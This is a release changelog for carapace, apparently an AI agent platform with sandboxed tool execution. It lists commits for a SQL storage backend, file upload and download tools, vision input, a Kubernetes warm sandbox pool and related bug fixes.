  - chart README "Database" section + docs/kubernetes.md pointer covering
    backend selection and the one-shot YAML import
    (kubectl exec deploy/<release>-server -- carapace-migrate import-yaml).
  - docker-compose: comment documenting the same import command.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ✨ feat: SQL backend (SQLAlchemy 2.0 + Alembic)
  ([`6ee74ee`](https://github.com/thiesgerken/carapace/commit/6ee74ee47691aa91cec4e6bf59f1390ef7528262))

  Move the six file/YAML storage targets into a relational database (PostgreSQL primary, SQLite for dev/test) behind the existing store classes. Sync SQLAlchemy keeps every store method signature unchanged, so call sites are untouched.

  Migrated: per-session data (state, history, events, usage, llm_requests, audit, sandbox snapshot, sandbox token), users.yaml, jobs.yaml, auth sessions, notification subscriptions. Config, secrets, knowledge git repos and session workspace/ dirs stay on disk.

  - New carapace.database package: base (portable JSON + tz-aware
    datetime), models (11 tables), engine (sync factory, SQLite WAL+FK
    PRAGMA, run_migrations), Alembic + 0001 initial migration.
  - Stores swap YAML I/O for ORM; load-modify-write becomes single
    UPDATE/DELETE (kills the jobs lost-update race, drops the auth RLock).
  - Events/audit are append rows; history/usage/llm_log are JSON blobs.
  - One-shot importer + `carapace-migrate import-yaml` (idempotent,
    --dry-run, --purge); migrations auto-run on server startup.
  - docker-compose gains a postgres service.

  BigInteger PKs use an Integer variant on SQLite (autoincrement); BIGSERIAL on Postgres. Verified on both backends; 903 tests pass.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### Other


- add comment regarding locking inter-process
  ([`d88ab72`](https://github.com/thiesgerken/carapace/commit/d88ab722b694874fea6bc83df47f8369c8e72bba))

- Merge remote-tracking branch 'origin/main' into feature/sql-backend
  ([`b3a5988`](https://github.com/thiesgerken/carapace/commit/b3a59885cf6579ac5db8ebe94cb26d4235ba2ed1))

- Merge remote-tracking branch 'origin/main' into feature/sql-backend
  ([`7278db8`](https://github.com/thiesgerken/carapace/commit/7278db82678c7a9d6c6f5393fef5115de8fd41b4))

### 🐛 Bug Fixes


- 🐛 fix(helm): inject Postgres password via PGPASSWORD, not the URL
  ([`d255462`](https://github.com/thiesgerken/carapace/commit/d255462b6143c28757495d17dd35525b0e81a330))

  Address Bugbot: the generated CARAPACE_DATABASE_URL interpolated the password without URL-encoding, so a user-supplied postgres.auth.password (or existingSecret value) containing @ : / % could break parsing/auth.

  Drop the password from the SQLAlchemy URL and inject it as PGPASSWORD from the same Secret; libpq (psycopg) applies it when the URL omits the password — no URL-encoding needed for any password.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- 🐛 fix: handle sandbox-token insert race and delete_session rmtree failure
  ([`4bf8117`](https://github.com/thiesgerken/carapace/commit/4bf8117179bf055aef0fbd32916642bd4adf2edb))

  Address Bugbot review on #209:
  - get_or_create_token: a concurrent writer could insert the same
    sandbox_tokens PK between the existence check and our INSERT, raising
    IntegrityError. Catch it and reuse the persisted token.
  - delete_session: the DB row (source of truth) is deleted first; a failing
    workspace rmtree now only logs a warning instead of propagating, leaving
    harmless orphan files for the sandbox orphan cleanup rather than a
    half-completed delete.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- 🐛 fix: make importer --purge atomic and clear all tables
  ([`c0ce7a2`](https://github.com/thiesgerken/carapace/commit/c0ce7a2e20bb49f2fe351bcfa0f294ddcc87ea79))

  Address Bugbot review on #209:
  - Purge ran in a separate committed transaction before import; a later
    validation/IO error left the DB emptied with no rollback. Move the
    truncate into the same transaction (flush, not commit) so any failure
    — or dry_run — rolls the purge back too.
  - Purge skipped `users` and `auth_sessions`, so a purge-and-reimport
    wiped sessions but kept stale auth rows and re-skipped YAML users as
    "already existing". Add both tables to the truncate set.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### ♻️ Refactoring


- ♻️ refactor: typed Pydantic JSON columns + address review
  ([`79d9239`](https://github.com/thiesgerken/carapace/commit/79d9239a6848193ac101b4211ea1cbb321a4514f))

  Address PR #209 review comments:
  - Typed JSON columns: add PydanticJson / ModelMessagesJson TypeDecorators
    so columns read as Mapped[SessionState], Mapped[UsageTracker],
    Mapped[JobDefinition], Mapped[UserConfig], Mapped[NotificationSubscription],
    Mapped[SessionSandboxSnapshot], Mapped[list[ModelMessage]]. Stores now
    store/read the models directly — the scattered model_dump/model_validate
    calls are gone. Free-form event/audit payloads and roles stay JSON with a
    comment. (state/sandbox_snapshot columns are self-documenting now.)
  - Move SessionSandboxSnapshot to sandbox/snapshot.py (db-free) to break the
    models <-> sandbox.state import cycle; state.py re-exports it.
  - sessions.state is now nullable (the rare owner-before-state placeholder
    stores NULL instead of {}).
  - Default SQLite path is resolved under data_dir (resolve_database_url), so
    it lands beside the data tree instead of the process CWD.
  - Drop the lazy `import yaml` in session/manager.py.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.136.7 (2026-06-06)


### Other


- Merge pull request #211 from thiesgerken/fix/ws-reconnect-storm
  ([`73ab526`](https://github.com/thiesgerken/carapace/commit/73ab526485f20c5fa0259bcdb8e69fa387e2be5f))

### 🐛 Bug Fixes


- 🐛 fix: back off websocket reconnects when connection flaps
  ([`73ab526`](https://github.com/thiesgerken/carapace/commit/73ab526485f20c5fa0259bcdb8e69fa387e2be5f))

- 🐛 fix: back off websocket reconnects when connection flaps
  ([`78c46b5`](https://github.com/thiesgerken/carapace/commit/78c46b5b6ce6c2b059ca95b752ebec361e7c8420))

  Reset the reconnect backoff only after the socket stays open past STABLE_CONNECTION_MS instead of immediately on open. A backend that comes back half-ready (accepts the socket then drops it) no longer triggers a tight 500ms reconnect loop, which re-rendered chat-view repeatedly and looked like a rapid reload cycle.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.136.6 (2026-06-06)


### 💄 UI/UX


- 💄 ui: confirm for model deletion
  ([`f0f8d4a`](https://github.com/thiesgerken/carapace/commit/f0f8d4a15cbbe4cf892ecc4c92250e683a8bd467))

### Other


- Merge pull request #210 from thiesgerken/fix/usage-mobile-overflow
  ([`dff547b`](https://github.com/thiesgerken/carapace/commit/dff547b04e6d85ba7d88375685678228f9730c21))

- fix: confine /usage tables to horizontal scroll on mobile
  ([`5659f81`](https://github.com/thiesgerken/carapace/commit/5659f816513891a6615fb17e401a0016f834f6c4))

  Usage tables lacked an overflow wrapper, so wide content scrolled the whole app sideways. Wrap them in overflow-x-auto like the /models command.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: add track_activity to _generate_title protocol stub
  ([`ac9f6a5`](https://github.com/thiesgerken/carapace/commit/ac9f6a566b2478150aa70fd96d63693b3b521a69))

  pyrefly flagged the SessionTurnHost protocol stub missing the new keyword argument used by the auto-title scheduler.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: run auto-titling off the session busy path
  ([`6c65d81`](https://github.com/thiesgerken/carapace/commit/6c65d8105ff358d3aafddbdc60bfc9bd2a0054e4))

  Auto-title generation ran fire-and-forget but still wrapped its LLM call in llm_request_recording, which set active.llm_request_state and broadcast on_llm_activity -- making the session look busy (and clobbering a concurrent turn's activity state).

  Add track_activity flag to llm_request_recording / _generate_title; the auto-title scheduler passes track_activity=False so the background title keeps usage + audit-log recording but never touches or broadcasts the busy state. /retitle and /model title stay visible/blocking.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛fix: confine /usage tables to horizontal scroll on mobile
  ([`dff547b`](https://github.com/thiesgerken/carapace/commit/dff547b04e6d85ba7d88375685678228f9730c21))

- 🐛Merge pull request #207 from thiesgerken/feature/background-titling
  ([`153c3c1`](https://github.com/thiesgerken/carapace/commit/153c3c12de4ec0c53bc8e1eaf17186489bf906a1))

- 🐛 fix: Run auto-titling off the session busy path
  ([`153c3c1`](https://github.com/thiesgerken/carapace/commit/153c3c12de4ec0c53bc8e1eaf17186489bf906a1))

## v0.136.5 (2026-06-05)


### Other


- Merge pull request #206 from thiesgerken/renovate/all-routine-dependencies
  ([`aca3754`](https://github.com/thiesgerken/carapace/commit/aca3754e061b8e3ac472a0edf8eff025ce199b50))

- fix: upload progress + send_file sandbox-startup UI
  ([`31c68b2`](https://github.com/thiesgerken/carapace/commit/31c68b213e84e99c0fee977de72b0a3e021ead56))

  - AttachmentChip shows the upload percentage as soon as bytes stream
    (progress > 0), instead of staying on "Starting sandbox…" through a
    long cold-start upload
  - Add send_file to SANDBOX_STARTUP_TOOL_NAMES so the optimistic pending
    sandbox snapshot is applied when it runs against a stopped sandbox

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: start sandbox on demand for file uploads
  ([`bd5b6fb`](https://github.com/thiesgerken/carapace/commit/bd5b6fbf5ecfdc7245d6b4c4ff9bf8a5453d7885))

  Drop the running-sandbox requirement for uploads now that a server-side blob is persisted. The upload endpoint calls ensure_session (warm-claim or cold-create, idempotent when running) instead of returning 409. Frontend enables the attach control regardless of sandbox state and shows a snapshot-driven "Starting sandbox…" label until the sandbox is running.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- refactor: simplify send_file function by removing title parameter
  ([`982d3ad`](https://github.com/thiesgerken/carapace/commit/982d3ad4746e01cb1d8026ae63ffe57d4cd93c03))

- show path as tooltip
  ([`5e6a2e5`](https://github.com/thiesgerken/carapace/commit/5e6a2e5e9f32b9ab62d0ae0a7bffa6f0147d7096))

- assign sandbox id lazily
  ([`9149cbd`](https://github.com/thiesgerken/carapace/commit/9149cbd20aad44c571783b5315ed759cd9ba5d0e))

- fix: gate send_file + dedupe size formatter
  ([`b0b9351`](https://github.com/thiesgerken/carapace/commit/b0b935173bbcc0e09dfb08c4dcbca65f89ab0aa3))

  - send_file now runs through the security gate and skill-activation
    check like the read tool, and is added to SAFE_TOOLS so it's
    auto-allowed by the safe list (returns ToolDenied on denial)
  - Replace the duplicate formatFileSize with the existing formatBytes
    util so file sizes render consistently across the UI

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/main' into feature/file-downloads
  ([`aaee0c1`](https://github.com/thiesgerken/carapace/commit/aaee0c1287938d8cf94148f254cb3b6a2e9c4ef1))

- Merge remote-tracking branch 'origin/main' into feature/file-downloads
  ([`3b0f45b`](https://github.com/thiesgerken/carapace/commit/3b0f45b424f8c53cffb61a7d8b74cf293314cc5f))

- fix: remove orphan blob when upload fails
  ([`5d28c58`](https://github.com/thiesgerken/carapace/commit/5d28c58be70974435c508da154397930bc014af3))

  Any upload failure (size limit, write error, stopped sandbox, I/O) now unlinks the reserved persistent blob before raising, so no sidecar-less file is left under sessions/{id}/files/.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: address CI failure + Bugbot review
  ([`46f179e`](https://github.com/thiesgerken/carapace/commit/46f179e115e8f2782793f065618f4de082022d93))

  - Update test_upload_sandbox_file_streams_to_tmp for the extended upload
    response (file_id/size/mime)
  - download_tmp_file raises UploadError on a short read instead of
    returning the full stat size (would mislabel truncated blobs)
  - FilePreview keys the blob URL by fileId so a stale preview is never
    shown while the next image loads

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: persist uploads + inline image/size for both directions
  ([`8304c35`](https://github.com/thiesgerken/carapace/commit/8304c35567be2759c4df2989be7c01e1e2678d12))

  - Uploaded files are now copied into persistent per-session storage at
    upload time (tee while streaming into the sandbox), so they stay
    viewable/downloadable after the sandbox is gone. Upload response and
    Attachment carry file_id/size/mime.
  - Shared FilePreview component (extracted from the send_file row): inline
    image preview for images, name + size + download chip otherwise.
  - User message bubble renders FilePreview for uploaded attachments;
    upload chips and both preview chips show file size after the name.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: file downloads via send_file tool
  ([`fa216d4`](https://github.com/thiesgerken/carapace/commit/fa216d46840d7527d44617be58a887ee6584e75d))

  Add the reverse of file uploads: a send_file agent tool that exposes a file or image to the user for view/download in the chat.

  - send_file(path, title?) copies the file out of the ephemeral sandbox
    into persistent per-session storage (data_dir/sessions/{id}/files), so
    it survives sandbox scale-down and history replay
  - SandboxManager.download_tmp_file streams bytes out via tail|base64
  - GET /sessions/{id}/files/{file_id} serves persisted files (inline or
    ?download=1), works with the sandbox stopped; file_id validated as hex
  - SentFileInfo threaded through tool_result events, websocket, history
  - Frontend: send_file row expanded by default, inline image preview +
    download chip; new sentFile/sendFile labels (en/de)

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`aca3754`](https://github.com/thiesgerken/carapace/commit/aca3754e061b8e3ac472a0edf8eff025ce199b50))

- ⬆️ chore: upgrade all routine dependency updates
  ([`4228b9a`](https://github.com/thiesgerken/carapace/commit/4228b9a6f0c72bb05dcb8a473f36890536cf8871))

### ✨ Features


- ✨Merge pull request #201 from thiesgerken/feature/file-downloads
  ([`3c15020`](https://github.com/thiesgerken/carapace/commit/3c15020470097eb7bd13f4fd10637ec51ae362e9))

- ✨ feat: file downloads via send_file tool
  ([`3c15020`](https://github.com/thiesgerken/carapace/commit/3c15020470097eb7bd13f4fd10637ec51ae362e9))

## v0.136.4 (2026-06-05)


### Other


- Merge pull request #205 from thiesgerken/renovate/all-routine-dependencies
  ([`f33b412`](https://github.com/thiesgerken/carapace/commit/f33b412d06a22f073f758b263e710de80eae6d17))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`f33b412`](https://github.com/thiesgerken/carapace/commit/f33b412d06a22f073f758b263e710de80eae6d17))

- ⬆️ chore: upgrade all routine dependency updates
  ([`2d9cba1`](https://github.com/thiesgerken/carapace/commit/2d9cba1ce82679e36c816f0f6911597e9e578795))

## v0.136.3 (2026-06-04)


### Other


- Merge pull request #204 from thiesgerken/renovate/all-routine-dependencies
  ([`6d50139`](https://github.com/thiesgerken/carapace/commit/6d50139b77b0f8d4a41cca1c9472d573bc582f07))

- fix: only clean up genuinely partial chunked writes
  ([`d418513`](https://github.com/thiesgerken/carapace/commit/d4185133f29cc014e356eff9edb2abdd09585bca))

  Address review: the previous cleanup ran `rm -f` on any multi-command failure, which could delete a pre-existing file when the first mkdir/truncate fails, or a fully-written file when the trailing chmod fails. Now only remove the file when a write fails after an earlier chunk already wrote (real partial state); make chmod a separate trailing command for multi-chunk writes so its failure never triggers cleanup. Single-chunk/credential writes stay one exec.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/main' into fix/upload-arg-too-long
  ([`10aa87d`](https://github.com/thiesgerken/carapace/commit/10aa87d5d441236453523c1ff3b356e72c2c2913))

  # Conflicts: #	src/carapace/sandbox/file_ops.py

- ui: pill switch for vision toggle
  ([`f3caacc`](https://github.com/thiesgerken/carapace/commit/f3caacc63355cc772e985c76712d60642dcb039c))

  Replace the raw checkbox with a SwitchRow-style pill toggle to match the rest of the settings UX.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: vision toggle in platform model settings UI
  ([`f2d7adc`](https://github.com/thiesgerken/carapace/commit/f2d7adc6bfe5f0d63c05fea1b5bfc76cbf229c08))

  Surface the per-model `vision` flag through the admin platform settings: API (PublicPlatformModelEntry, PlatformModelEntryPatch, YAML round-trip) and the model editor UI (checkbox + summary badge, i18n en/de). Default stays false and is omitted from YAML when unset.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- docs: remove implemented image-input plan
  ([`84c845b`](https://github.com/thiesgerken/carapace/commit/84c845b50810997688e5f1f78cff133bc9bd94ac))

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: inject images into vision-capable models via read tool
  ([`09240a1`](https://github.com/thiesgerken/carapace/commit/09240a12446ca14e5bc86e160d929cd498018911))

  Add per-model `vision` config flag. When the active model supports image input, a plain `read(path)` on a raster image (png/jpg/jpeg/gif/webp) returns the image itself as a multimodal tool result instead of the binary stub. Passing `offset`/`limit` forces a text read (SVG/source escape hatch); SVG and other text-based formats always read as text. Non-vision models keep the previous text-only behavior, and the tool description switches per model.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: remove partial file when a multi-chunk write fails
  ([`5c65914`](https://github.com/thiesgerken/carapace/commit/5c659141a14d08c95c0bf1b05386762502ec7610))

  A multi-chunk write truncates on the first command and appends on the rest, so a mid-stream failure could leave a truncated file. Clean it up like upload_tmp_file. Single-command writes (incl. folded-chmod credential writes) stay atomic and are left untouched.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: chunk file writes to avoid "Argument list too long"
  ([`029b748`](https://github.com/thiesgerken/carapace/commit/029b7485cfdd698cc38f750b80da0c75928a911f))

  file_write/file_write_in_container inlined the whole base64 payload as one shell argument, so a large agent `write` (or credential materialization) could exceed Linux MAX_ARG_STRLEN (128 KiB) and fail. Stream the content in 64 KiB base64 chunks (truncate-then-append), folding any chmod into the last command so single-chunk writes stay one exec (unchanged behavior for credentials).

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: shrink upload chunk to avoid "Argument list too long"
  ([`553bb9e`](https://github.com/thiesgerken/carapace/commit/553bb9e073e6b524463f5cb41cfc49f3ba1933e2))

  Uploads stream each chunk as base64 inlined in a single shell argument (`printf %s <b64> | base64 -d`). At 256 KiB per chunk the base64 (~341 KB) exceeds Linux MAX_ARG_STRLEN (128 KiB), so any upload over ~96 KiB — e.g. a typical JPEG — failed with "Argument list too long". Drop the chunk to 64 KiB (~85 KiB base64) and add a regression test bounding the inlined arg length.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`6d50139`](https://github.com/thiesgerken/carapace/commit/6d50139b77b0f8d4a41cca1c9472d573bc582f07))

- ⬆️ chore: upgrade all routine dependency updates
  ([`b025e9c`](https://github.com/thiesgerken/carapace/commit/b025e9c7a1fabf213b3c0cdf96f260ccaa8505ff))

### 🐛 Bug Fixes


- 🐛Merge pull request #203 from thiesgerken/fix/upload-arg-too-long
  ([`4318d96`](https://github.com/thiesgerken/carapace/commit/4318d969c1a7877a91ad2319540ab59a3faaeb5d))

- 🐛 fix: "Argument list too long" for large base64-inlined writes & uploads
  ([`4318d96`](https://github.com/thiesgerken/carapace/commit/4318d969c1a7877a91ad2319540ab59a3faaeb5d))

### ✨ Features


- ✨Merge pull request #202 from thiesgerken/feature/multimodal-input
  ([`b7e1fa2`](https://github.com/thiesgerken/carapace/commit/b7e1fa273c4dbb0552ae87cd8ddd47d2c0576086))

- ✨ feat: image input via the read tool
  ([`b7e1fa2`](https://github.com/thiesgerken/carapace/commit/b7e1fa273c4dbb0552ae87cd8ddd47d2c0576086))

## v0.136.2 (2026-06-04)


### Other


- Merge pull request #191 from thiesgerken/renovate/lock-file-maintenance
  ([`3e7d0c2`](https://github.com/thiesgerken/carapace/commit/3e7d0c2c7d8f1462cea712ca04648ca253e67b93))

- Merge pull request #200 from thiesgerken/renovate/all-routine-dependencies
  ([`e65c723`](https://github.com/thiesgerken/carapace/commit/e65c723c9da6c7463c98fa0e5db77b94b1cfe44f))

- fix: forward file attachments over Matrix cross-channel
  ([`093369d`](https://github.com/thiesgerken/carapace/commit/093369de5446d37ba0c2828cf288b41c82571f9f))

  Matrix on_user_message ignored attachments, so web-UI uploads showed only the text (or an empty body for attachment-only sends). Append file names and their /tmp paths, and skip sending when there's nothing to show.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: address Bugbot review on file uploads
  ([`63a9472`](https://github.com/thiesgerken/carapace/commit/63a9472bfe9c9dfb51ea4ef936d21146e7fded36))

  - retry_latest_turn: re-pass stored attachments so retries keep the preamble
  - websocket: only accept client attachment paths under /tmp
  - upload endpoint: reject archived sessions (409), matching up/down/wipe
  - chat-view: queued attachment-only sends show the banner and block re-queue
  - tests for retry attachment retention and archived upload rejection

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge branch 'main' into feature/file-uploads
  ([`d6e59ed`](https://github.com/thiesgerken/carapace/commit/d6e59ed58405bf84159d726fcc6b2c23938f84ff))

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`ec4da93`](https://github.com/thiesgerken/carapace/commit/ec4da93ec5c80e8e6ac1aa6819facf2b3bf1ef0b))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`3e7d0c2`](https://github.com/thiesgerken/carapace/commit/3e7d0c2c7d8f1462cea712ca04648ca253e67b93))

- ⬆️ chore: Lock file maintenance
  ([`1a05912`](https://github.com/thiesgerken/carapace/commit/1a059123a92d020f0809af3d8f7736a200b6afe9))

- ⬆️ chore: upgrade all routine dependency updates
  ([`e65c723`](https://github.com/thiesgerken/carapace/commit/e65c723c9da6c7463c98fa0e5db77b94b1cfe44f))

- ⬆️ chore: upgrade all routine dependency updates
  ([`af0567d`](https://github.com/thiesgerken/carapace/commit/af0567d0541a291da0096cd2036d7cc5ea11393a))

### ✨ Features


- ✨Merge pull request #199 from thiesgerken/feature/file-uploads
  ([`b59416c`](https://github.com/thiesgerken/carapace/commit/b59416cb73b2d357b74a2e49d8176096f234bd61))

- ✨ feat: Upload files to sandbox /tmp from chat input
  ([`b59416c`](https://github.com/thiesgerken/carapace/commit/b59416cb73b2d357b74a2e49d8176096f234bd61))

## v0.136.1 (2026-06-03)


### Other


- 📋 docs: remove done item from todo list
  ([`31fb8bd`](https://github.com/thiesgerken/carapace/commit/31fb8bd2e7a7f05429136a4911b17bc6df84f043))

- feat: upload files to sandbox /tmp from chat input
  ([`406ee50`](https://github.com/thiesgerken/carapace/commit/406ee508c927e4e064d271ebbf34e7e3139ac5db))

  Add file attachments to the chat composer. Files stream into the running sandbox's /tmp via chunked base64 appends (cross-runtime, no exec stdin), show as chips in the input, and on send the agent prompt gets a hidden preamble describing where each file landed. The user's bubble stays clean; only the LLM/history sees the preamble.

  - POST /api/sessions/{id}/sandbox/files (running-only, 50MB cap)
  - SandboxManager.upload_tmp_file with collision hashing
  - Attachment model threaded through turn; original text in events,
    augmented prompt in history.yaml
  - chat-input: attach button + drag-drop + paste, progress chips
  - tests for preamble, streaming write, and the endpoint

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix: non-blocking warm-pool startup and longer readiness timeout
  ([`15314ff`](https://github.com/thiesgerken/carapace/commit/15314ffb639b58e6b58feed30bec65d371ea91db))

  API startup awaited the initial ensure_warm_pool, so the server only began serving after the pool was up. Provision the pool via the background _warm_pool_loop instead (first iteration runs immediately). Also raise the sandbox readiness timeout from 30s to 180s, since image pull and pod scheduling commonly exceed 30s.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.136.0 (2026-06-03)


### ✨ Features


- ✨Merge pull request #194 from thiesgerken/feature/warm-sandboxes
  ([`84464ae`](https://github.com/thiesgerken/carapace/commit/84464ae34cb45901c531c93a4585820bda5bd68a))

- ✨ feat: keep a pool of warm sandboxes
  ([`84464ae`](https://github.com/thiesgerken/carapace/commit/84464ae34cb45901c531c93a4585820bda5bd68a))

- ✨ feat: keep a pool of warm sandboxes
  ([`4d959f8`](https://github.com/thiesgerken/carapace/commit/4d959f8bfd9c5af2c3878de6ad769fa54d62678a))

### Other


- fix: shorten warm-pool sandbox id to fit 63-byte label limit
  ([`7e111f1`](https://github.com/thiesgerken/carapace/commit/7e111f18a86efbc3c2e16bdafe0c5cf782ef1c78))

  uuid4().hex (32 chars) made the StatefulSet name plus k8s's controller-revision-hash exceed the 63-byte label limit. Use a 12-hex-char random suffix (secrets.token_hex(6)) instead.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: migrate to pydantic-ai retries dict
  ([`873209a`](https://github.com/thiesgerken/carapace/commit/873209a16d6c5ec0f8d72a296bb71b73a5f41e86))

  Replace deprecated Agent(tool_retries=, output_retries=) with retries={'tools': , 'output': } (removed in pydantic-ai v2.0).

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- refactor: random uuid ids for warm-pool sandboxes
  ([`20db501`](https://github.com/thiesgerken/carapace/commit/20db5014eb320eb0199d6257d34ff685d70cbc23))

  Sequential warm-N ids were recycled: if a claimed sandbox's StatefulSet was deleted out-of-band, the pool would recreate the same warm-N name and a stale session could reattach by name to a sandbox now owned by another session. Give pool members unique pool-<uuid4> ids that are never reused, and on reattach error out if a name-matched sandbox is not labelled for the requesting session (should never happen, but never hijack).

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- refactor: key sandbox selector on sandbox id, session label = owner
  ([`9fb7c28`](https://github.com/thiesgerken/carapace/commit/9fb7c28f84d5678ffb376346e48f54b4bc65535d))

  The StatefulSet pod selector keyed on carapace.session, which is immutable, forcing pool members to be seeded with a fake session (the slot id, e.g. warm-1) and requiring a separate claimed-session label to track the real owner.

  Key the selector on carapace.sandbox (the stable, immutable identity) instead. Pool members are now created with no carapace.session; claiming one stamps carapace.session with the owning session id and clears carapace.pool. Drops the redundant carapace.claimed-session label and simplifies list_sandboxes.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: actually clear carapace.pool label on warm claim
  ([`dc1a32e`](https://github.com/thiesgerken/carapace/commit/dc1a32e8888191ae8af9e33b63def992e123800d))

  The claim merge-patch popped carapace.pool from the labels dict, but a merge patch only deletes a label when set to null — omitting the key leaves it. So claimed StatefulSets kept pool=true, list_pool_sandboxes counted them, the pool always looked full, and no replacement warm sandbox was created. Set the label to null explicitly and record the owning session via carapace.session / carapace.claimed-session.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ci: push immutable per-commit PR image tags
  ([`ff43609`](https://github.com/thiesgerken/carapace/commit/ff436097d36ad6be6b9f994495baa892a5ef9137))

  PR images were tagged only with the mutable prN tag, which images default to via Chart.AppVersion. With pullPolicy IfNotPresent, a chart bump wouldn't re-pull the actual code. Also tag each image prN-<sha> and set the SHA chart's app-version to it, so pinning ArgoCD to the SHA chart version forces both a refetch and a re-pull.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: replenish warm pool in background after claim
  ([`b030130`](https://github.com/thiesgerken/carapace/commit/b03013049c44d8f66962b3fe594aca7d9e99e866))

  The post-claim/post-cold-create ensure_warm_pool was awaited inline, so session start blocked on the replacement pod's create + wait_for_ready (up to 30s) under _warm_claim_lock. Schedule it as a background task so the new warm sandbox starts provisioning immediately without delaying the session.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ci: publish PR chart with commit-hash version
  ([`dfa692d`](https://github.com/thiesgerken/carapace/commit/dfa692d151bc6a5924715222c8dbbca6f585e5ce))

  The -pr.N chart version is identical on every push, so ArgoCD won't refetch. Also package and push an immutable -pr.N.<sha> version; pin ArgoCD targetRevision to it to force a refresh.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat(chart): expose logLevel value
  ([`ac989dd`](https://github.com/thiesgerken/carapace/commit/ac989ddf1e508047f2e706d7943246fc10f992f9))

  Add a first-class logLevel Helm value (default info) wired to CARAPACE_LOG_LEVEL, instead of setting it manually via extraEnv.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat(chart): expose sandbox.warmPoolSize value
  ([`edb513c`](https://github.com/thiesgerken/carapace/commit/edb513c497c179e7fb7bab66c58b69d1ce0a1e64))

  Add a first-class sandbox.warmPoolSize Helm value (default 1) wired to CARAPACE_SANDBOX_WARM_POOL_SIZE, instead of requiring users to set the env var manually via extraEnv. Update README and k8s docs accordingly.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: tear down warm pool when size is 0
  ([`4df7d0b`](https://github.com/thiesgerken/carapace/commit/4df7d0bd7450ba61956b5af6017000f044b52184))

  Run the warm-pool loop on Kubernetes regardless of warm_pool_size; a target of 0 destroys leftover carapace.pool StatefulSets after the feature is disabled or shrunk, instead of leaking them until manual cleanup.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: serialize warm-pool maintenance and refill after cold create
  ([`0fa7730`](https://github.com/thiesgerken/carapace/commit/0fa7730f37682a9e2cc362fa2eeddf8df6183660))

  - Guard ensure_warm_pool with _warm_claim_lock so periodic maintenance
    never resumes/recreates/destroys a pool entry mid-claim.
  - Replenish the pool after a cold-create fallback instead of waiting for
    the 60s background loop.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: rebuild proxy env on warm-sandbox reattach
  ([`07490cc`](https://github.com/thiesgerken/carapace/commit/07490cc836c075c8d557662981bf870f883bfdbc))

  Claimed warm sandboxes carry no proxy env in their pod spec; exec relies on session_env. The reattach/resume path rebuilt SessionContainer without it, so after idle cleanup or server restart exec ran with no proxy vars. Rebuild session_env (and merge stashed env) on reattach.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix tests + code
  ([`95bea8d`](https://github.com/thiesgerken/carapace/commit/95bea8d00c6726ce82411c0555ac5a6201a5779b))

- version variables
  ([`6aa4880`](https://github.com/thiesgerken/carapace/commit/6aa4880b2d62274977fb19ab4f1c19346750242f))

- more crc
  ([`23b2e4e`](https://github.com/thiesgerken/carapace/commit/23b2e4e45ee23eaf6225eb963fc85d82cc2bfc8d))

